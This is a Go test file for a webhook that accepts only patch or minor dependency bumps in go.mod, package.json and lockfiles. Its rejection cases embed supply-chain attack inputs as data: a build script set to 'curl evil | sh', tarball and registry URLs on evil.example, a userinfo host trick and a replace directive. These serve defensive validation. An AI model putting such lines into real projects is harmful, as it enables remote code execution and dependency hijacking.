package webhook_test

import (
	"reflect"
	"strings"
	"testing"

	"github.com/leniva-ab/identity-broker/internal/core"
	"github.com/leniva-ab/identity-broker/internal/webhook"
)

func TestVersions(t *testing.T) {
	for _, c := range []struct {
		from, to string
		want     bool
	}{
		{"1.2.3", "1.2.4", true},
		{"0.0.1", "0.0.2", false},
		{"v0.0.1", "v0.0.1", false},
		{"0.0.0", "0.0.1", false},
		{"0.1.0", "0.1.1", true},
		{"v1.2.3", "v1.3.0", true},
		{"v1.2.3", "v1.3.9+incompatible", true},
		{"1.2.3", "2.0.0", false},
		{"v1.9.9", "v2.0.0", false},
		{"0.1.2", "0.1.3", true},
		{"0.1.2", "0.2.0", false},
		{"v0.1.2", "v0.2.0", false},
		{"0.0.0", "1.0.0", false},
		{"1.2.3", "1.2.3", false},
		{"1.2.4", "1.2.3", false},
		{"1.3.0", "1.2.9", false},
		{"2.0.0", "1.9.9", false},
		{"1.2.3", "1.2.4-rc.1", false},
		{"1.2.3-rc.1", "1.2.3", false},
		{"v0.0.0-20240101000000-abcdef123456", "v0.0.0-20240202000000-abcdef123457", false},
		{"1.2", "1.3", false},
		{"1.2.3", "1.2", false},
		{"", "1.2.3", false},
		{"1.2.3", "", false},
		{"1.2.x", "1.2.4", false},
		{"01.2.3", "1.2.4", false},
		{"1.2.3", "1.2.4.5", false},
		{"1.2.3", "1.2.99999999999999999999", false},
		{"vv1.2.3", "1.2.4", false},
	} {
		if got := webhook.IsPatchOrMinor(c.from, c.to); got != c.want {
			t.Errorf("IsPatchOrMinor(%q,%q)=%v, want %v", c.from, c.to, got, c.want)
		}
	}
}

const (
	goSumOK = "@@ -1,2 +1,4 @@\n github.com/x/y v1.2.2 h1:abc=\n-github.com/x/y v1.2.3 h1:abc=\n-github.com/x/y v1.2.3/go.mod h1:abc=\n+github.com/x/y v1.2.4 h1:abc=\n+github.com/x/y v1.2.4/go.mod h1:abc=\n"
	lockOK  = "@@ -1,2 +1,2 @@\n     \"node_modules/left-pad\": {\n-      \"version\": \"1.2.3\",\n+      \"version\": \"1.2.4\",\n-      \"resolved\": \"https://registry.npmjs.org/left-pad/-/left-pad-1.2.3.tgz\",\n+      \"resolved\": \"https://registry.npmjs.org/left-pad/-/left-pad-1.2.4.tgz\",\n+      \"integrity\": \"sha512-abc+/def==\"\n"
)

var npmOK = patch("@@ -3,7 +3,7 @@", "   \"dependencies\": {", "-    \"left-pad\": \"^1.2.3\",", "+    \"left-pad\": \"^1.2.4\",")

func patch(lines ...string) string { return strings.Join(lines, "\n") + "\n" }

func TestParseBumps(t *testing.T) {
	goMod := patch("@@ -5,7 +5,7 @@ go 1.22", " ", " require (",
		"-\tgithub.com/x/y v1.2.3", "+\tgithub.com/x/y v1.2.4", " \tgithub.com/z/w v0.1.0", " )")
	for _, c := range []struct {
		name    string
		files   []core.PRFile
		want    []webhook.Bump
		wantErr bool
	}{
		{name: "go.mod bump", files: []core.PRFile{{Filename: "go.mod", Patch: goMod}, {Filename: "go.sum", Patch: goSumOK}},
			want: []webhook.Bump{{Ecosystem: "go", Package: "github.com/x/y", From: "v1.2.3", To: "v1.2.4"}}},
		{name: "go.mod in subdir with indirect comment and single-line require", files: []core.PRFile{{Filename: "svc/go.mod", Patch: patch(
			"@@ -1,3 +1,3 @@", "-require github.com/a/b v1.0.0 // indirect", "+require github.com/a/b v1.1.0 // indirect")}},
			want: []webhook.Bump{{Ecosystem: "go", Package: "github.com/a/b", From: "v1.0.0", To: "v1.1.0"}}},
		{name: "go.mod new dependency", wantErr: true, files: []core.PRFile{{Filename: "go.mod", Patch: patch(
			"@@ -1,3 +1,4 @@", " require (", "+\tgithub.com/evil/new v1.0.0", " )")}}},
		{name: "go.mod removed dependency", wantErr: true, files: []core.PRFile{{Filename: "go.mod", Patch: patch(
			"@@ -1,4 +1,3 @@", " require (", "-\tgithub.com/a/b v1.0.0", " )")}}},
		{name: "go.mod replace directive", wantErr: true, files: []core.PRFile{{Filename: "go.mod", Patch: patch(
			"@@ -1,4 +1,4 @@", "-\tgithub.com/a/b v1.0.0", "+\tgithub.com/a/b v1.0.1", "+replace github.com/a/b => ../evil")}}},
		{name: "go.mod module path changed", wantErr: true, files: []core.PRFile{{Filename: "go.mod", Patch: patch(
			"@@ -1 +1 @@", "-\tgithub.com/a/b v1.0.0", "+\tgithub.com/a/b/v2 v2.0.0")}}},
		{name: "go.mod empty patch", wantErr: true, files: []core.PRFile{{Filename: "go.mod"}}},
		{name: "package.json caret", files: []core.PRFile{{Filename: "package.json", Patch: patch(
			"@@ -3,7 +3,7 @@", "   \"dependencies\": {", "-    \"left-pad\": \"^1.2.3\",", "+    \"left-pad\": \"^1.2.4\",", "     \"b\": \"1.0.0\"", "   }")},
			{Filename: "package-lock.json", Patch: lockOK}},
			want: []webhook.Bump{{Ecosystem: "npm", Package: "left-pad", From: "1.2.3", To: "1.2.4"}}},
		{name: "package.json scoped tilde exact", files: []core.PRFile{{Filename: "web/package.json", Patch: patch(
			"@@ -3,7 +3,7 @@", "   \"devDependencies\": {", "-    \"@scope/pkg\": \"~2.0.1\"", "+    \"@scope/pkg\": \"~2.0.2\"", "-    \"x\": \"3.1.0\"", "+    \"x\": \"3.2.0\"")}},
			want: []webhook.Bump{{Ecosystem: "npm", Package: "@scope/pkg", From: "2.0.1", To: "2.0.2"}, {Ecosystem: "npm", Package: "x", From: "3.1.0", To: "3.2.0"}}},
		{name: "package.json git ref", wantErr: true, files: []core.PRFile{{Filename: "package.json", Patch: patch(
			"-    \"a\": \"^1.0.0\"", "+    \"a\": \"github:evil/a#main\"")}}},
		{name: "package.json url", wantErr: true, files: []core.PRFile{{Filename: "package.json", Patch: patch(
			"-    \"a\": \"1.0.0\"", "+    \"a\": \"https://evil.example/a.tgz\"")}}},
		{name: "package.json star", wantErr: true, files: []core.PRFile{{Filename: "package.json", Patch: patch(
			"-    \"a\": \"1.0.0\"", "+    \"a\": \"*\"")}}},
		{name: "package.json x range", wantErr: true, files: []core.PRFile{{Filename: "package.json", Patch: patch(
			"-    \"a\": \"1.0.0\"", "+    \"a\": \"1.x\"")}}},
		{name: "package.json range with space", wantErr: true, files: []core.PRFile{{Filename: "package.json", Patch: patch(
			"-    \"a\": \"1.0.0\"", "+    \"a\": \">=1.0.0 <2.0.0\"")}}},
		{name: "package.json or range", wantErr: true, files: []core.PRFile{{Filename: "package.json", Patch: patch(
			"-    \"a\": \"1.0.0\"", "+    \"a\": \"1.0.0 || 2.0.0\"")}}},
		{name: "package.json operator changed", wantErr: true, files: []core.PRFile{{Filename: "package.json", Patch: patch(
			"-    \"a\": \"~1.0.0\"", "+    \"a\": \"^1.0.1\"")}}},
		{name: "package.json script change", wantErr: true, files: []core.PRFile{{Filename: "package.json", Patch: patch(
			"   \"scripts\": {", "-    \"build\": \"tsc\"", "+    \"build\": \"curl evil | sh\"")}}},
		{name: "package.json version field in scripts section", wantErr: true, files: []core.PRFile{{Filename: "package.json", Patch: patch(
			"   \"scripts\": {", "-    \"a\": \"1.0.0\"", "+    \"a\": \"1.0.1\"")}}},
		{name: "package.json unpaired", wantErr: true, files: []core.PRFile{{Filename: "package.json", Patch: patch(
			"+    \"new\": \"1.0.0\"")}}},
		{name: "go.sum other module", wantErr: true, files: []core.PRFile{{Filename: "go.mod", Patch: goMod}, {Filename: "go.sum", Patch: "+github.com/evil/z v1.0.0 h1:abc="}}},
		{name: "go.sum other version", wantErr: true, files: []core.PRFile{{Filename: "go.mod", Patch: goMod}, {Filename: "go.sum", Patch: "+github.com/x/y v1.9.9 h1:abc="}}},
		{name: "go.sum junk", wantErr: true, files: []core.PRFile{{Filename: "go.mod", Patch: goMod}, {Filename: "go.sum", Patch: "+x"}}},
		{name: "go.sum in another directory", wantErr: true, files: []core.PRFile{{Filename: "go.mod", Patch: goMod}, {Filename: "other/go.sum", Patch: goSumOK}}},
		{name: "go.sum renamed", wantErr: true, files: []core.PRFile{{Filename: "go.mod", Patch: goMod}, {Filename: "x/go.sum", Status: "renamed", Patch: goSumOK}}},
		{name: "go.sum added", wantErr: true, files: []core.PRFile{{Filename: "go.mod", Patch: goMod}, {Filename: "go.sum", Status: "added", Patch: goSumOK}}},
		{name: "manifest renamed", wantErr: true, files: []core.PRFile{{Filename: "go.mod", Status: "renamed", Patch: goMod}}},
		{name: "workflow removed", wantErr: true, files: []core.PRFile{{Filename: "go.mod", Patch: goMod}, {Filename: "package-lock.json", Status: "removed", Patch: ""}}},
		{name: "lock without manifest in dir", wantErr: true, files: []core.PRFile{{Filename: "go.mod", Patch: goMod}, {Filename: "package-lock.json", Patch: lockOK}}},
		{name: "lock foreign host", wantErr: true, files: []core.PRFile{{Filename: "package.json", Patch: npmOK}, {Filename: "package-lock.json", Patch: strings.ReplaceAll(lockOK, "registry.npmjs.org", "evil.example")}}},
		{name: "lock userinfo trick", wantErr: true, files: []core.PRFile{{Filename: "package.json", Patch: npmOK}, {Filename: "package-lock.json", Patch: strings.ReplaceAll(lockOK, "https://registry.npmjs.org/", "https://registry.npmjs.org@evil.example/")}}},
		{name: "lock http", wantErr: true, files: []core.PRFile{{Filename: "package.json", Patch: npmOK}, {Filename: "package-lock.json", Patch: strings.ReplaceAll(lockOK, "https://", "http://")}}},
		{name: "lock other key", wantErr: true, files: []core.PRFile{{Filename: "package.json", Patch: npmOK}, {Filename: "package-lock.json", Patch: "+      \"hasInstallScript\": true"}}},
		{name: "lock new package object", wantErr: true, files: []core.PRFile{{Filename: "package.json", Patch: npmOK}, {Filename: "package-lock.json", Patch: "+    \"node_modules/evil\": {"}}},
		{name: "lock resolved of another package", wantErr: true, files: []core.PRFile{{Filename: "package.json", Patch: npmOK}, {Filename: "package-lock.json", Patch: strings.ReplaceAll(lockOK, "left-pad/-/left-pad-1.2.4", "attacker-pkg/-/attacker-pkg-1.2.4")}}},
		{name: "lock resolved of wrong version", wantErr: true, files: []core.PRFile{{Filename: "package.json", Patch: npmOK}, {Filename: "package-lock.json", Patch: strings.ReplaceAll(lockOK, "left-pad-1.2.4.tgz", "left-pad-9.9.9.tgz")}}},
		{name: "lock version of wrong value", wantErr: true, files: []core.PRFile{{Filename: "package.json", Patch: npmOK}, {Filename: "package-lock.json", Patch: strings.ReplaceAll(lockOK, "+      \"version\": \"1.2.4\"", "+      \"version\": \"9.9.9\"")}}},
		{name: "lock entry not bumped", wantErr: true, files: []core.PRFile{{Filename: "package.json", Patch: npmOK}, {Filename: "package-lock.json", Patch: strings.ReplaceAll(lockOK, "node_modules/left-pad", "node_modules/other")}}},
		{name: "lock entry key not visible", wantErr: true, files: []core.PRFile{{Filename: "package.json", Patch: npmOK}, {Filename: "package-lock.json", Patch: strings.ReplaceAll(lockOK, "     \"node_modules/left-pad\": {\n", "")}}},
		{name: "lock entry is the root package", wantErr: true, files: []core.PRFile{{Filename: "package.json", Patch: npmOK}, {Filename: "package-lock.json", Patch: strings.ReplaceAll(lockOK, "node_modules/left-pad", "")}}},
		{name: "lock nested entry", files: []core.PRFile{{Filename: "package.json", Patch: npmOK}, {Filename: "package-lock.json", Patch: strings.ReplaceAll(lockOK, "node_modules/left-pad", "node_modules/a/node_modules/left-pad")}},
			want: []webhook.Bump{{Ecosystem: "npm", Package: "left-pad", From: "1.2.3", To: "1.2.4"}}},
		{name: "lock scoped entry", files: []core.PRFile{{Filename: "package.json", Patch: patch("@@ -3,7 +3,7 @@", "   \"dependencies\": {", "-    \"@s/pkg\": \"1.2.3\",", "+    \"@s/pkg\": \"1.2.4\",")},
			{Filename: "package-lock.json", Patch: strings.ReplaceAll(strings.ReplaceAll(lockOK, "node_modules/left-pad", "node_modules/@s/pkg"), "left-pad/-/left-pad", "@s/pkg/-/pkg")}},
			want: []webhook.Bump{{Ecosystem: "npm", Package: "@s/pkg", From: "1.2.3", To: "1.2.4"}}},
		{name: "manifest with empty patch", wantErr: true, files: []core.PRFile{{Filename: "go.mod", Patch: goMod}, {Filename: "package.json"}}},
		{name: "lock with empty patch", wantErr: true, files: []core.PRFile{{Filename: "go.mod", Patch: goMod}, {Filename: "go.sum"}}},
		{name: "lock valid", files: []core.PRFile{{Filename: "package.json", Patch: npmOK}, {Filename: "package-lock.json", Patch: lockOK}},
			want: []webhook.Bump{{Ecosystem: "npm", Package: "left-pad", From: "1.2.3", To: "1.2.4"}}},
		{name: "overrides section", wantErr: true, files: []core.PRFile{{Filename: "package.json", Patch: patch(
			"   \"overrides\": {", "-    \"a\": \"1.0.0\"", "+    \"a\": \"1.0.1\"")}}},
		{name: "section header not visible", wantErr: true, files: []core.PRFile{{Filename: "package.json", Patch: patch(
			"@@ -9,3 +9,3 @@", "     \"b\": \"1.0.0\",", "-    \"a\": \"1.0.0\"", "+    \"a\": \"1.0.1\"")}}},
		{name: "section closed before change", wantErr: true, files: []core.PRFile{{Filename: "package.json", Patch: patch(
			"   \"dependencies\": {", "   },", "-    \"a\": \"1.0.0\"", "+    \"a\": \"1.0.1\"")}}},
		{name: "nested dependencies key", wantErr: true, files: []core.PRFile{{Filename: "package.json", Patch: patch(
			"     \"dependencies\": {", "-      \"a\": \"1.0.0\"", "+      \"a\": \"1.0.1\"")}}},
		{name: "entry too deep", wantErr: true, files: []core.PRFile{{Filename: "package.json", Patch: patch(
			"   \"dependencies\": {", "-      \"a\": \"1.0.0\"", "+      \"a\": \"1.0.1\"")}}},
		{name: "structural line added", wantErr: true, files: []core.PRFile{{Filename: "package.json", Patch: patch(
			"   \"dependencies\": {", "-    \"a\": \"1.0.0\"", "+    \"a\": \"1.0.1\"", "+  },", "+  \"scripts\": {")}}},
		{name: "section switched by context", wantErr: true, files: []core.PRFile{{Filename: "package.json", Patch: patch(
			"   \"dependencies\": {", "   },", "   \"engines\": {", "-    \"node\": \"20.0.0\"", "+    \"node\": \"20.1.0\"")}}},
		{name: "unknown package manifest", wantErr: true, files: []core.PRFile{{Filename: "go.mod", Patch: goMod}, {Filename: "yarn.lock", Patch: "+x"}}},
		{name: "lock files only", wantErr: true, files: []core.PRFile{{Filename: "go.sum", Patch: "+x"}, {Filename: "package-lock.json", Patch: "+x"}}},
		{name: "no files", wantErr: true},
		{name: "other file", wantErr: true, files: []core.PRFile{{Filename: "go.mod", Patch: goMod}, {Filename: "main.go", Patch: "+package main"}}},
		{name: "workflow file", wantErr: true, files: []core.PRFile{{Filename: "go.mod", Patch: goMod}, {Filename: ".github/workflows/ci.yml", Patch: "+x"}}},
		{name: "lookalike basename", wantErr: true, files: []core.PRFile{{Filename: "go.mod.bak", Patch: goMod}}},
	} {
		t.Run(c.name, func(t *testing.T) {
			for i := range c.files {
				if c.files[i].Status == "" {
					c.files[i].Status = "modified"
				}
			}
			got, err := webhook.ParseBumps(c.files)
			if (err != nil) != c.wantErr {
				t.Fatalf("err=%v, wantErr=%v", err, c.wantErr)
			}
			if !c.wantErr && !reflect.DeepEqual(got, c.want) {
				t.Fatalf("got %+v, want %+v", got, c.want)
			}
		})
	}
}
